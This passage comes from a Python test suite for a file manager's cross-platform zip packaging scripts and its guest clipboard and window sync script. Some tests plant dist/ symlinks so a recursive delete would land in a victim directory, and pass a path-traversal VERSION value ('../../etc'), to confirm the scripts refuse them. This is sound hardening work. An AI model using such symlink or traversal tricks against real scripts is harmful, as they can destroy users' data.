              "macos zip: printed SHA-256 line matches the zip")
        check(not (fix / "dist/crabbyfiles-macos-arm64").exists(),
              "macos zip: stage dir removed after zipping")

    # macOS --apps zip: core + the selected suite bundle only.
    proc = run(["sh", mac, "--apps=terminal",
                str(bins / "crabbyfiles"), "x86_64"])
    zpath = fix / "dist/crabby-suite-macos-x86_64.zip"
    check(proc.returncode == 0 and zpath.is_file(),
          f"macos zip: --apps suite zip written ({proc.stderr})")
    if zpath.is_file():
        entries = zip_entries(zpath)
        check(any(n.startswith("Crabby Terminal.app/") for n in entries)
              and any(n.startswith("CrabbyFiles.app/") for n in entries)
              and not any(n.startswith("Crabby Paint.app/")
                          for n in entries),
              "macos zip: --apps=terminal stages core + terminal only")

    # Refusals write no zip. Strict-args refusals are rc2.
    for args, label, rc in ((["--bogus"], "unknown option", 2),
                        (["--suite=all", "--apps=terminal"],
                         "repeated suite/apps selection", 2),
                        (["--apps="], "empty --apps", 2),
                        (["--suite=all", "--help"],
                         "--help with other args", 2),
                        ([str(bins / "crabbyfiles"), "ppc64"],
                         "unsupported arch", None)):
        proc = run(["sh", mac, *args])
        check(proc.returncode == rc if rc else proc.returncode != 0,
              f"macos zip: {label} refused")

    # A planted dist/ symlink must not redirect the stage
    # rm -rf into its target (previously deleted the
    # same-named stage dir inside the victim, rc0).
    zip_victim = tmp / "zip-victim"
    (zip_victim / "crabbyfiles-macos-arm64").mkdir(parents=True)
    (zip_victim / "crabbyfiles-macos-arm64/keep.txt").write_text("keep\n")
    shutil.rmtree(fix / "dist")
    (fix / "dist").symlink_to(zip_victim, target_is_directory=True)
    proc = run(["sh", mac, str(bins / "crabbyfiles"), "arm64"])
    check(proc.returncode == 2,
          f"macos zip: symlinked dist refused rc2 ({proc.stderr})")
    check((zip_victim / "crabbyfiles-macos-arm64/keep.txt")
          .read_text() == "keep\n",
          "macos zip: symlinked dist victim stage intact")
    check(not (zip_victim / "crabbyfiles-macos-arm64.zip").exists(),
          "macos zip: no zip written through symlinked dist")
    (fix / "dist").unlink()

    # A fifo staged doc must refuse in preflight, before the
    # stage dir is rm -rf'd (cp of a fifo would hang forever).
    if hasattr(os, "mkfifo"):
        stage_keep = fix / "dist/crabbyfiles-macos-arm64"
        stage_keep.mkdir(parents=True)
        (stage_keep / "keep.txt").write_text("keep\n")
        doc = fix / "packaging/macos/INSTALL-MACOS.md"
        doc.unlink()
        os.mkfifo(doc)
        try:
            proc = subprocess.run(
                ["sh", mac, str(bins / "crabbyfiles"), "arm64"],
                capture_output=True, text=True, timeout=30)
            check(proc.returncode == 1
                  and "not a regular file" in proc.stderr,
                  f"macos zip: fifo INSTALL-MACOS.md refused "
                  f"({proc.stderr})")
        except subprocess.TimeoutExpired:
            check(False, "macos zip: fifo INSTALL-MACOS.md hung")
        check((stage_keep / "keep.txt").read_text() == "keep\n",
              "macos zip: fifo doc refusal left stage intact")
        doc.unlink()
        shutil.copy(ROOT / "packaging/macos/INSTALL-MACOS.md", doc)
        shutil.rmtree(fix / "dist")

    # Linux zip: core binary + LICENSE + README (the
    # crabbyfiles-linux-x86_64.zip release asset), exec bit
    # inside the zip, printed SHA line matches, stage cleaned.
    linux = str(fix / "packaging/linux/package-zip.sh")
    proc = run(["sh", linux, str(bins / "crabbyfiles"), "x86_64"])
    zpath = fix / "dist/crabbyfiles-linux-x86_64.zip"
    check(proc.returncode == 0 and zpath.is_file(),
          f"linux zip: core zip written ({proc.stderr})")
    if zpath.is_file():
        entries = zip_entries(zpath)
        exe = entries.get("crabbyfiles")
        check(exe is not None
              and (exe.external_attr >> 16) & 0o111,
              "linux zip: binary staged executable")
        check(set(entries) == {"crabbyfiles", "LICENSE", "README.md"},
              "linux zip: exactly binary + LICENSE + README staged")
        check(sha_line_ok(proc, zpath),
              "linux zip: printed SHA-256 line matches the zip")
        check(not (fix / "dist/crabbyfiles-linux-x86_64").exists(),
              "linux zip: stage dir removed after zipping")
    for args, label, rc in ((["--bogus"], "unknown option", 2),
                        (["--help", "x"], "--help with other args", 2),
                        ([str(bins / "crabbyfiles"), "ppc64"],
                         "unsupported arch", 1),
                        ([str(bins / "no-such-binary"), "x86_64"],
                         "missing binary", 1)):
        proc = run(["sh", linux, *args])
        check(proc.returncode == rc,
              f"linux zip: {label} refused rc{rc}")
    # Symlinked dist/ and fifo staged doc refuse before the
    # stage rm -rf, victims intact (macOS twins above).
    zip_victim = tmp / "linux-zip-victim"
    (zip_victim / "crabbyfiles-linux-x86_64").mkdir(parents=True)
    (zip_victim / "crabbyfiles-linux-x86_64/keep.txt").write_text("keep\n")
    shutil.rmtree(fix / "dist", ignore_errors=True)
    (fix / "dist").symlink_to(zip_victim, target_is_directory=True)
    proc = run(["sh", linux, str(bins / "crabbyfiles"), "x86_64"])
    check(proc.returncode == 2
          and (zip_victim / "crabbyfiles-linux-x86_64/keep.txt")
          .read_text() == "keep\n",
          "linux zip: symlinked dist refused rc2, victim intact")
    (fix / "dist").unlink()
    if hasattr(os, "mkfifo"):
        stage_keep = fix / "dist/crabbyfiles-linux-x86_64"
        stage_keep.mkdir(parents=True)
        (stage_keep / "keep.txt").write_text("keep\n")
        readme = fix / "README.md"
        readme.unlink()
        os.mkfifo(readme)
        try:
            proc = subprocess.run(
                ["sh", linux, str(bins / "crabbyfiles"), "x86_64"],
                capture_output=True, text=True, timeout=30)
            check(proc.returncode == 1
                  and "not a regular file" in proc.stderr,
                  f"linux zip: fifo README.md refused ({proc.stderr})")
        except subprocess.TimeoutExpired:
            check(False, "linux zip: fifo README.md hung")
        check((stage_keep / "keep.txt").read_text() == "keep\n",
              "linux zip: fifo doc refusal left stage intact")
        readme.unlink()
        shutil.copy(ROOT / "README.md", readme)
        shutil.rmtree(fix / "dist")

    # Windows zip (cross script, SKIP_BUILD): exe + DLL side by
    # side under the versioned stage dir, docs staged, version
    # parsed from Cargo.toml.
    rel = fix / "target/x86_64-pc-windows-gnu/release"
    rel.mkdir(parents=True)
    for name in ("crabbyfiles.exe", "crabby_shell.dll"):
        (rel / name).write_text("stub\n")
    win = str(fix / "packaging/windows/package-zip.sh")
    env = dict(os.environ, SKIP_BUILD="1")
    proc = run(["bash", win], env=env)
    version = next(line.split('"')[1] for line in
                   (ROOT / "crates/app/Cargo.toml").read_text()
                   .splitlines() if line.startswith("version"))
    stage = f"crabbyfiles-{version}-windows-x64"
    zpath = fix / "dist" / f"{stage}.zip"
    check(proc.returncode == 0 and zpath.is_file(),
          f"windows zip: SKIP_BUILD zip written ({proc.stderr})")
    if zpath.is_file():
        names = set(zip_entries(zpath))
        want = {f"{stage}/crabbyfiles.exe",
                f"{stage}/crabby_shell.dll", f"{stage}/LICENSE",
                f"{stage}/README.md", f"{stage}/docs/USER_GUIDE.md",
                f"{stage}/docs/SHELL_INTEGRATION.md"}
        check(want <= names,
              "windows zip: exe + DLL + license + README + docs staged")
        check(sha_line_ok(proc, zpath),
              "windows zip: printed SHA-256 line matches the zip")

    # Missing DLL: refuses, no new zip (the exe alone is an
    # incomplete distribution -- no Explorer thumbnails).
    (rel / "crabby_shell.dll").unlink()
    zpath.unlink(missing_ok=True)
    proc = run(["bash", win], env=env)
    check(proc.returncode != 0 and not zpath.exists(),
          "windows zip: missing crabby_shell.dll refused, no zip")

    # VERSION override names the zip.
    (rel / "crabby_shell.dll").write_text("stub\n")
    proc = run(["bash", win],
               env=dict(env, VERSION="9.9.9-test"))
    check(proc.returncode == 0
          and (fix / "dist/crabbyfiles-9.9.9-test-windows-x64.zip")
          .is_file(),
          "windows zip: VERSION override names the zip")

    # Strict args/env: extra args, a typoed SKIP_BUILD, and a
    # path-shaped VERSION (it names the rm -rf'd stage dir) are
    # refused rc2 before anything is built or removed.
    for label, argv, extra in (
            ("extra arg", ["bash", win, "--bogus"], {}),
            ("SKIP_BUILD typo", ["bash", win],
             {"SKIP_BUILD": "yes"}),
            ("path VERSION", ["bash", win],
             {"VERSION": "../../etc"}),
            ("slash VERSION", ["bash", win],
             {"VERSION": "1/2"})):
        proc = run(argv, env=dict(env, **extra))
        check(proc.returncode == 2,
              f"windows zip: {label} refused rc2")

    # A planted dist/ symlink must not redirect the stage
    # rm -rf into its target (previously deleted the
    # same-named stage dir inside the victim, rc0); a
    # symlinked stage dir and a non-directory dist/ refuse
    # the same way, before anything is removed.
    win_victim = tmp / "win-zip-victim"
    (win_victim / stage).mkdir(parents=True)
    (win_victim / stage / "keep.txt").write_text("keep\n")
    shutil.rmtree(fix / "dist")
    (fix / "dist").symlink_to(win_victim, target_is_directory=True)
    proc = run(["bash", win], env=env)
    check(proc.returncode == 2,
          f"windows zip: symlinked dist refused rc2 ({proc.stderr})")
    check((win_victim / stage / "keep.txt").read_text() == "keep\n",
          "windows zip: symlinked dist victim stage intact")
    check(not (win_victim / f"{stage}.zip").exists(),
          "windows zip: no zip written through symlinked dist")
    (fix / "dist").unlink()
    (fix / "dist").mkdir()
    (fix / "dist" / stage).symlink_to(win_victim / stage,
                                      target_is_directory=True)
    proc = run(["bash", win], env=env)
    check(proc.returncode == 2,
          "windows zip: symlinked stage dir refused rc2")
    check((win_victim / stage / "keep.txt").read_text() == "keep\n",
          "windows zip: symlinked stage victim intact")
    shutil.rmtree(fix / "dist")
    (fix / "dist").write_text("not a dir\n")
    proc = run(["bash", win], env=env)
    check(proc.returncode == 2,
          "windows zip: non-directory dist refused rc2")
    (fix / "dist").unlink()

    # Bounded input reads: a fifo/oversized Cargo.toml must
    # refuse without hanging (version parse), and a fifo staged
    # doc must refuse before the stage dir is rm -rf'd.
    cargo = fix / "crates/app/Cargo.toml"
    cargo_text = cargo.read_text()
    cargo.unlink()
    os.mkfifo(cargo)
    try:
        proc = run(["bash", win], env=env, timeout=10)
        check(proc.returncode != 0 and "Cargo.toml" in proc.stderr,
              "windows zip: fifo Cargo.toml refused without "
              "hanging")
    except subprocess.TimeoutExpired:
        check(False, "windows zip: fifo Cargo.toml refused "
                     "without hanging")
    cargo.unlink()
    cargo.write_text(cargo_text + "#" + "x" * 65536 + "\n")
    proc = run(["bash", win], env=env, timeout=10)
    check(proc.returncode != 0 and "Cargo.toml" in proc.stderr,
          "windows zip: oversized Cargo.toml refused whole")
    cargo.write_text(cargo_text)
    (fix / "dist" / stage).mkdir(parents=True)
    (fix / "dist" / stage / "keep.txt").write_text("keep\n")
    readme = fix / "README.md"
    readme_text = readme.read_text()
    readme.unlink()
    os.mkfifo(readme)
    try:
        proc = run(["bash", win], env=env, timeout=10)
        check(proc.returncode != 0
              and (fix / "dist" / stage / "keep.txt")
              .read_text() == "keep\n",
              "windows zip: fifo README refused, stage intact")
    except subprocess.TimeoutExpired:
        check(False, "windows zip: fifo README refused, "
                     "stage intact")
    readme.unlink()
    readme.write_text(readme_text)
    shutil.rmtree(fix / "dist")

    # The .ps1 twin cannot run here; pin it to the same staged
    # set, version source, and SHA line as the .sh.
    ps1 = (ROOT / "packaging/windows/package-zip.ps1").read_text()
    for needle in ("crabbyfiles.exe", "crabby_shell.dll", "LICENSE",
                   "README.md", "USER_GUIDE.md",
                   "SHELL_INTEGRATION.md", "crates\\app\\Cargo.toml",
                   "Compress-Archive", "Get-FileHash",
                   "crabbyfiles-$Version-windows-x64",
                   "-p crabbyfiles -p crabby-shell-dll",
                   # Same plain-version rule as package-zip.sh: the
                   # version names the Remove-Item -Recurse'd stage
                   # dir, so a path-shaped -Version must throw.
                   r"'^[0-9]+\.[0-9]+\.[0-9]+([-.+][0-9A-Za-z.-]+)?$'",
                   "$Version.Length -gt 64"):
        check(needle in ps1, f"package-zip.ps1 contains {needle!r}")
    # Same dist/stage guard as package-zip.sh (#461): the stage
    # dir is Remove-Item -Recurse'd, so a junction/symlink dist\
    # or stage dir must throw before anything is built or
    # removed, not redirect the recursive delete into its target.
    for needle in ("[System.IO.FileAttributes]::ReparsePoint",
                   "Assert-PlainDirectory $DistDir",
                   "Assert-PlainDirectory $StageDir",
                   "is a junction/symlink",
                   "is not a directory"):
        check(needle in ps1, f"package-zip.ps1 contains {needle!r}")
    check(ps1.index("Assert-PlainDirectory $DistDir")
          < ps1.index("cargo build --release"),
          "package-zip.ps1 guards dist before building")
    check(ps1.index("Assert-PlainDirectory $StageDir")
          < ps1.index("Remove-Item $StageDir -Recurse"),
          "package-zip.ps1 guards stage before recursive remove")
    # Every shipped .ps1 is an advanced script: without
    # [CmdletBinding()] an unknown/typoed named parameter silently
    # lands in $args instead of erroring (e.g. -SmokeTest typo
    # would skip the installer smoke and still exit 0).
    for rel in ("packaging/windows/package-zip.ps1",
                "packaging/windows/build-installer.ps1",
                "packaging/windows/msix/build-msix.ps1",
                ".github/scripts/windows-smoke.ps1"):
        check("[CmdletBinding()]" in (ROOT / rel).read_text(),
              f"{rel} is [CmdletBinding()] (unknown params error)")
    # windows-smoke.ps1: params validated before any mkdir, temp
    # base picked before Join-Path (the old RUNNER_TEMP->TEMP
    # fallback was dead code: Join-Path throws on the unset var
    # first), and the PE subsystem assert is a bounded header read
    # with MZ/PE signature checks, not a whole-file read that
    # throws on truncation or passes on a random file.
    smoke = (ROOT / ".github/scripts/windows-smoke.ps1").read_text()
    for needle in ("must not be empty", "-Exe not found",
                   "neither RUNNER_TEMP nor TEMP is set",
                   "Join-Path $tempBase", "$head[0] -eq 0x4D",
                   "$head[$eLfanew] -eq 0x50",
                   "($eLfanew + 24 + 70) -le $read"):
        check(needle in smoke, f"windows-smoke.ps1 contains {needle!r}")
    check("ReadAllBytes" not in smoke,
          "windows-smoke.ps1 does not read the whole exe")
    check(smoke.index("must not be empty")
          < smoke.index("New-Item -ItemType Directory -Force $OutDir"),
          "windows-smoke.ps1 validates params before mkdir")
    check(smoke.index("$tempBase = $env:RUNNER_TEMP")
          < smoke.index("Join-Path $tempBase"),
          "windows-smoke.ps1 picks temp base before Join-Path")
    # Destination guard (macos-smoke.sh twin, package-zip.ps1
    # naming): a junction/symlink -OutDir, log, screenshot, or
    # crabby-smoke temp root must throw before any mkdir/write/
    # launch, not append/write through into its target.
    for needle in ("[System.IO.FileAttributes]::ReparsePoint",
                   "Assert-PlainDirectory $OutDir",
                   "Assert-PlainFile $log",
                   "Assert-PlainDirectory $root",
                   "Assert-PlainFile $env:CRABBY_SETTINGS_FILE",
                   "is a junction/symlink"):
        check(needle in smoke, f"windows-smoke.ps1 contains {needle!r}")
    check(smoke.index("Assert-PlainDirectory $OutDir")
          < smoke.index("New-Item -ItemType Directory -Force $OutDir"),
          "windows-smoke.ps1 guards OutDir before mkdir")
    check(smoke.index("Assert-PlainDirectory $root")
          < smoke.index('New-Item -ItemType Directory -Force '
                          '(Join-Path $fixture "AlphaFolder")'),
          "windows-smoke.ps1 guards temp root before fixture mkdir")


def test_guest_agent(tmp):
    """Guest seam sync loop: checker pin + fake-tool cycles.

    Fixture evidence only -- no live guest or real clipboard
    tool. The fake agent copies producer input to --out (the
    Rust producers own parsing/caps); what is pinned here is
    the script's byte movement, echo suppression, private
    modes, and refusals."""
    checker = ROOT / "packaging/guest-agent/check-guest-agent.py"
    proc = run([sys.executable, str(checker)])
    check(proc.returncode == 0,
          f"check-guest-agent rc{proc.returncode} ({proc.stderr.strip()})")
    fixture = tmp / "guest-fixture"
    shutil.copytree(ROOT / "packaging/guest-agent",
                    fixture / "packaging/guest-agent")
    unit = fixture / "packaging/guest-agent/systemd/crabby-guest-sync.service"
    unit.write_text(unit.read_text().replace("--loop", "--once"))
    proc = run([sys.executable, str(checker), "--root", str(fixture)])
    check(proc.returncode == 1 and "--loop" in proc.stderr,
          "check-guest-agent catches a desynced sync unit")

    bindir = tmp / "guest-bin"
    bindir.mkdir()
    fake_agent = bindir / "crabby-guest-agent"
    clip_state = tmp / "fake-clipboard"
    fake_agent.write_text(
        "#!/usr/bin/env python3\n"
        "import os, pathlib, sys, time\n"
        "args = sys.argv[1:]\n"
        "def val(flag):\n"
        "    return args[args.index(flag) + 1] if flag in args else None\n"
        "clip = pathlib.Path(os.environ['CRABBY_FAKE_CLIPBOARD'])\n"
        "if args and args[0] == 'window-control':\n"
        "    log = os.environ.get('CRABBY_FAKE_WC_LOG')\n"
        "    if log:\n"
        "        with open(log, 'a') as fh:\n"
        "            fh.write(' '.join(args) + '\\n')\n"
        "    if os.environ.get('CRABBY_FAKE_WC_FAIL'):\n"
        "        print('fake window-control refusal', file=sys.stderr)\n"
        "        sys.exit(1)\n"
        "    print('window-control applied=1 refused=0')\n"
        "    sys.exit(0)\n"
        "if args and args[0] == 'drag-drop':\n"
        "    log = os.environ.get('CRABBY_FAKE_DRAG_LOG')\n"
        "    if log:\n"
        "        with open(log, 'a') as fh:\n"
        "            fh.write(' '.join(args) + '\\n')\n"
        "    if os.environ.get('CRABBY_FAKE_DRAG_FAIL'):\n"
        "        print('fake drag-drop refusal', file=sys.stderr)\n"
        "        print('second line must not be logged', file=sys.stderr)\n"
        "        sys.exit(1)\n"
        "    sys.exit(0)\n"
        "if '--apply' in args:\n"
        "    seam = pathlib.Path(val('--seam'))\n"
        "    if not (seam.is_file() and seam.stat().st_size):\n"
        "        sys.exit(1)\n"
        "    if val('--apply') in ('x11', 'wayland') and '--execute' in args:\n"
        "        clip.write_bytes(seam.read_bytes())\n"
        "        with open(str(clip) + '.applies', 'a') as fh:\n"
        "            fh.write('apply\\n')\n"
        "        time.sleep(float(os.environ.get('CRABBY_FAKE_SERVE_SLEEP', '2')))\n"
        "    sys.exit(0)\n"
        "src, out = val('--input'), val('--out')\n"
        "if args and args[0] == 'clipboard' and val('--from') in ('x11', 'wayland'):\n"
        "    pathlib.Path(out).write_bytes(clip.read_bytes())\n"
        "    sys.exit(0)\n"
        "if val('--from') in ('x11', 'wayland'):\n"
        "    pathlib.Path(out).write_text('513\\tNative ' + val('--from') + '\\tfocused\\n')\n"
        "    sys.exit(0)\n"
        "data = pathlib.Path(src).read_bytes() if src else sys.stdin.buffer.read()\n"
        "pathlib.Path(out).write_bytes(data)\n")
    fake_agent.chmod(0o755)
    clip_state.write_text("guest hello")
    fake_xclip = bindir / "xclip"
    fake_xclip.write_text(
        "#!/bin/sh\n"
        f"clip='{clip_state}'\n"
        "for a in \"$@\"; do\n"
        "  if [ \"$a\" = -o ]; then cat \"$clip\"; exit 0; fi\n"
        "  if [ \"$a\" = -i ]; then cat > \"$clip\"; exit 0; fi\n"
        "done\n"
        "exit 2\n")
    fake_xclip.chmod(0o755)
    fake_wmctrl = bindir / "wmctrl"
    fake_wmctrl.write_text(
        "#!/bin/sh\n"
        "if [ -n \"${CRABBY_FAKE_WMCTRL_LOG:-}\" ]; then "
        "echo \"$@\" >> \"$CRABBY_FAKE_WMCTRL_LOG\"; fi\n"
        "echo '0x1 0 host Title'\n")
    fake_wmctrl.chmod(0o755)
    fake_swaymsg = bindir / "swaymsg"
    fake_swaymsg.write_text(
        "#!/bin/sh\n"
        "if [ -n \"${CRABBY_FAKE_SWAYMSG_LOG:-}\" ]; then "
        "echo \"$@\" >> \"$CRABBY_FAKE_SWAYMSG_LOG\"; fi\n"
        "echo '{\"type\":\"root\"}'\n")
    fake_swaymsg.chmod(0o755)
    # Fake hyprctl: the fake agent copies enumerator output
    # to the feed verbatim (the Rust producer owns parsing
    # real `hyprctl clients -j` JSON), so this emits feed
    # lines directly: two titled windows and one with an
    # empty title for the unapplied path.
    fake_hyprctl = bindir / "hyprctl"
    fake_hyprctl.write_text(
        "#!/bin/sh\n"
        "if [ -n \"${CRABBY_FAKE_HYPRCTL_LOG:-}\" ]; then "
        "echo \"$@\" >> \"$CRABBY_FAKE_HYPRCTL_LOG\"; fi\n"
        "printf '514\\tHypr Title\\tfocused\\n'\n"
        "printf '515\\t\\tfocused\\n'\n"
        "printf '516\\tOther Window\\n'\n")
    fake_hyprctl.chmod(0o755)

    script = ROOT / "packaging/guest-agent/crabby-guest-sync.sh"
    state = tmp / "guest-state"
    env = dict(os.environ)
    env["CRABBY_FAKE_CLIPBOARD"] = str(clip_state)
    env["CRABBY_GUEST_XCLIP_BIN"] = str(fake_xclip)
    env["CRABBY_GUEST_WMCTRL_BIN"] = str(fake_wmctrl)
    base = [str(script), "--once", "--state-dir", str(state),
            "--feed", "wmctrl", "--clipboard", "xclip",
            "--agent-bin", str(fake_agent)]
    proc = run(base, env=env)
    check(proc.returncode == 0 and not state.exists(),
          "guest sync dry run creates no state")
    proc = run([*base, "--execute"], env=env)
    seam = state / "clipboard.seam"
    check(proc.returncode == 0
          and (state / "windows.feed").read_text().strip().endswith("Title")
          and seam.read_text() == "guest hello",
          f"guest sync once writes feed+seam rc{proc.returncode} "
          f"({proc.stderr.strip()})")
    check(oct(state.stat().st_mode)[-3:] == "700"
          and oct(seam.stat().st_mode)[-3:] == "600",
          "guest sync state 0700, seam 0600")
    # Host-originated seam: applied to the guest clipboard,
    # and the next intake of those same bytes is echo, not a
    # write-back.
    seam.write_text("host hello")
    proc = run([*base, "--execute"], env=env)
    check(proc.returncode == 0 and clip_state.read_text() == "host hello"
          and seam.read_text() == "host hello",
          "guest sync applies host seam without echo")
    clip_state.write_text("guest again")
    proc = run([*base, "--execute"], env=env)
    check(proc.returncode == 0 and seam.read_text() == "guest again",
          "guest sync intakes new guest clipboard")
    victim = tmp / "victim"
    victim.mkdir()
    link = tmp / "guest-link"
    link.symlink_to(victim, target_is_directory=True)
    proc = run([str(script), "--once", "--execute",
                "--state-dir", str(link), "--feed", "none",
                "--clipboard", "none",
                "--agent-bin", str(fake_agent)], env=env)
    check(proc.returncode == 1 and not any(victim.iterdir()),
          "guest sync refuses symlinked state dir, victim intact")
    # Native X11 feed: no enumerator pipe, agent enumerates.
    proc = run([str(script), "--once", "--execute",
                "--state-dir", str(state), "--feed", "x11",
                "--clipboard", "none",
                "--agent-bin", str(fake_agent)], env=env)
    check(proc.returncode == 0
          and (state / "windows.feed").read_text()
          == "513\tNative x11\tfocused\n",
          f"guest sync x11 feed writes native feed rc{proc.returncode} "
          f"({proc.stderr.strip()})")
    # Native Wayland feed: same native path as x11.
    proc = run([str(script), "--once", "--execute",
                "--state-dir", str(state), "--feed", "wayland",
                "--clipboard", "none",
                "--agent-bin", str(fake_agent)], env=env)
    check(proc.returncode == 0
          and (state / "windows.feed").read_text()
          == "513\tNative wayland\tfocused\n",
          f"guest sync wayland feed writes native feed rc{proc.returncode} "
          f"({proc.stderr.strip()})")
    # Native X11 clipboard: intake reads the selection via
    # the agent; host seam is served by a background agent
    # process and its echo is suppressed.
    clip_state.write_text("native guest")
    xstate = tmp / "guest-state-x11"
    xbase = [str(script), "--once", "--state-dir", str(xstate),
             "--feed", "none", "--clipboard", "x11",
             "--agent-bin", str(fake_agent)]
    proc = run([*xbase, "--execute"], env=env)
    xseam = xstate / "clipboard.seam"
    check(proc.returncode == 0 and xseam.read_text() == "native guest",
          f"guest sync x11 clipboard intakes native selection "
          f"rc{proc.returncode} ({proc.stderr.strip()})")
    xseam.write_text("native host")
    proc = run([*xbase, "--execute"], env=env)
    check(proc.returncode == 0 and clip_state.read_text() == "native host"
          and xseam.read_text() == "native host",
          f"guest sync x11 clipboard serves host seam without echo "
          f"rc{proc.returncode} ({proc.stderr.strip()})")
    # Native Wayland clipboard: same native path as x11
    # (data-control intake; host seam served in background).
    clip_state.write_text("wayland guest")
    wstate = tmp / "guest-state-wayland"
    wbase = [str(script), "--once", "--state-dir", str(wstate),
             "--feed", "none", "--clipboard", "wayland",
             "--agent-bin", str(fake_agent)]
    proc = run([*wbase, "--execute"], env=env)
    wseam = wstate / "clipboard.seam"
    check(proc.returncode == 0 and wseam.read_text() == "wayland guest",
          f"guest sync wayland clipboard intakes native selection "
          f"rc{proc.returncode} ({proc.stderr.strip()})")
    wseam.write_text("wayland host")
    proc = run([*wbase, "--execute"], env=env)
    check(proc.returncode == 0 and clip_state.read_text() == "wayland host"
          and wseam.read_text() == "wayland host",
          f"guest sync wayland clipboard serves host seam without echo "
          f"rc{proc.returncode} ({proc.stderr.strip()})")
    # Serve liveness (loop mode): the fake serve process
    # dies ~0.3s after each apply; the loop must notice and
    # re-apply the unchanged seam instead of silently
    # leaving the host bytes unserved.
    import time as time_mod
    lstate = tmp / "guest-state-liveness"
    lstate.mkdir()
    (lstate / "clipboard.seam").write_text("liveness host")
    clip_state.write_text("stale guest")
    applies = pathlib.Path(str(clip_state) + ".applies")
    applies.write_text("")
    lenv = dict(env)
    lenv["CRABBY_FAKE_SERVE_SLEEP"] = "0.3"
    loop = subprocess.Popen(
        [str(script), "--loop", "--execute",
         "--interval-ms", "100",
         "--state-dir", str(lstate), "--feed", "none",
         "--clipboard", "x11",
         "--agent-bin", str(fake_agent)],
        env=lenv, stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL)
    try:
        deadline = time_mod.time() + 10
        while time_mod.time() < deadline:
            if applies.read_text().count("apply") >= 2:
                break
            time_mod.sleep(0.1)
    finally:
        loop.terminate()
        loop.wait(timeout=10)
    check(applies.read_text().count("apply") >= 2
          and clip_state.read_text() == "liveness host"
          and (lstate / "clipboard.seam").read_text() == "liveness host",
          "guest sync loop re-applies seam after serve death")
    # Drag-drop watch (default): seam + drop dirs created
    # 0700, agent invoked names-only via --sync-drop; the
    # script never prints dropped names.
    drag_log = tmp / "fake-drag.log"
    denv = dict(env)
    denv["CRABBY_FAKE_DRAG_LOG"] = str(drag_log)
    dstate = tmp / "guest-state-drag"
    dbase = [str(script), "--once", "--state-dir", str(dstate),
             "--feed", "none", "--clipboard", "none",
             "--agent-bin", str(fake_agent)]
    proc = run(dbase, env=denv)
    check(proc.returncode == 0 and not dstate.exists()
          and "drag-drop: watch" in proc.stdout,
          "guest sync drag-drop dry run prints plan, creates no state")
    proc = run([*dbase, "--execute"], env=denv)
    drop = dstate / "drag-drop" / "drop"
    check(proc.returncode == 0 and drop.is_dir()
          and oct((dstate / "drag-drop").stat().st_mode)[-3:] == "700"
          and oct(drop.stat().st_mode)[-3:] == "700"
          and drag_log.read_text().strip() == (
              f"drag-drop --dir {dstate / 'drag-drop'} "
              f"--sync-drop {drop} --execute"),
          f"guest sync drag-drop creates 0700 dirs and syncs "
          f"rc{proc.returncode} ({proc.stderr.strip()})")
    # --drag-drop none: no dirs, no invocation.
    nstate = tmp / "guest-state-drag-none"
    drag_log.write_text("")
    proc = run([str(script), "--once", "--execute",
                "--state-dir", str(nstate), "--feed", "none",
                "--clipboard", "none", "--drag-drop", "none",
                "--agent-bin", str(fake_agent)], env=denv)
    check(proc.returncode == 0
          and not (nstate / "drag-drop").exists()
          and drag_log.read_text() == "",
          "guest sync --drag-drop none skips seam entirely")
    # Agent failure: cycle rc1, first error line only,
    # last offer kept (dirs untouched).
    fenv = dict(denv)
    fenv["CRABBY_FAKE_DRAG_FAIL"] = "1"
    proc = run([*dbase, "--execute"], env=fenv)
    check(proc.returncode == 1
          and "keeping last offer" in proc.stderr
          and "fake drag-drop refusal" in proc.stderr
          and "second line" not in proc.stderr
          and drop.is_dir(),
          "guest sync drag-drop failure rc1, bounded first line")
    # Symlinked drop dir refused, victim intact.
    dvictim = tmp / "drag-victim"
    dvictim.mkdir()
    drop.rmdir()
    drop.symlink_to(dvictim, target_is_directory=True)
    proc = run([*dbase, "--execute"], env=denv)
    check(proc.returncode == 1 and not any(dvictim.iterdir()),
          "guest sync refuses symlinked drag-drop drop dir")
    # Window control: daemon seam applied via wmctrl in
    # order (wmctrl feed never goes native), seq state
    # advances, re-run applies nothing new, malformed seam
    # refused whole with state intact, x11 feed applies
    # natively via the agent with wmctrl never invoked,
    # native failure counted, and --window-control none
    # skips entirely.
    wmctrl_log = tmp / "fake-wmctrl.log"
    wmctrl_log.write_text("")
    wc_log = tmp / "fake-window-control.log"
    wc_log.write_text("")
    cenv = dict(env)
    cenv["CRABBY_FAKE_WMCTRL_LOG"] = str(wmctrl_log)
    cenv["CRABBY_FAKE_WC_LOG"] = str(wc_log)
    cenv["CRABBY_GUEST_WMCTRL_BIN"] = str(fake_wmctrl)
    cstate = tmp / "guest-state-control"
    cstate.mkdir()
    cseam = cstate / "window-control.seam"
    cseam.write_text("#session sess-1\n1\tfocus\t42\n2\tclose\t43\n")
    cbase = [str(script), "--once", "--execute",
             "--state-dir", str(cstate), "--feed", "wmctrl",
             "--clipboard", "none", "--drag-drop", "none",
             "--agent-bin", str(fake_agent)]
    proc = run(cbase, env=cenv)
    check(proc.returncode == 0
          and "-i -a 0x2a" in wmctrl_log.read_text()
          and "-i -c 0x2b" in wmctrl_log.read_text()
          and wc_log.read_text() == ""
          and (cstate / "window-control.applied").read_text()
          == "sess-1 2\n",
          f"guest sync window-control applies focus+close "
          f"rc{proc.returncode} ({proc.stderr.strip()})")
    wmctrl_log.write_text("")
    proc = run(cbase, env=cenv)
    check(proc.returncode == 0
          and "-i" not in wmctrl_log.read_text(),
          "guest sync window-control re-run applies nothing new")
    cseam.write_text("#session sess-1\n3\tbogus\t44\n")
    proc = run(cbase, env=cenv)
    check(proc.returncode == 1
          and "refusing whole" in proc.stderr
          and (cstate / "window-control.applied").read_text()
          == "sess-1 2\n",
          "guest sync window-control malformed seam refused whole")
    cseam.write_text("#session sess-2\n1\tfocus\t45\n")
    proc = run([*cbase, "--window-control", "none"], env=cenv)
    check(proc.returncode == 0
          and "-i -a 0x2d" not in wmctrl_log.read_text(),
          "guest sync --window-control none skips seam entirely")
    # X11 feed: native apply via the agent in order,
    # wmctrl never invoked, seq state advances.
    wc_log.write_text("")
    wmctrl_log.write_text("")
    wcstate = tmp / "guest-state-control-x11"
    wcstate.mkdir()
    (wcstate / "window-control.seam").write_text(
        "#session sess-4\n1\tfocus\t47\n2\tclose\t48\n")
    xbase_wc = [str(script), "--once", "--execute",
                "--state-dir", str(wcstate), "--feed", "x11",
                "--clipboard", "none", "--drag-drop", "none",
                "--agent-bin", str(fake_agent)]
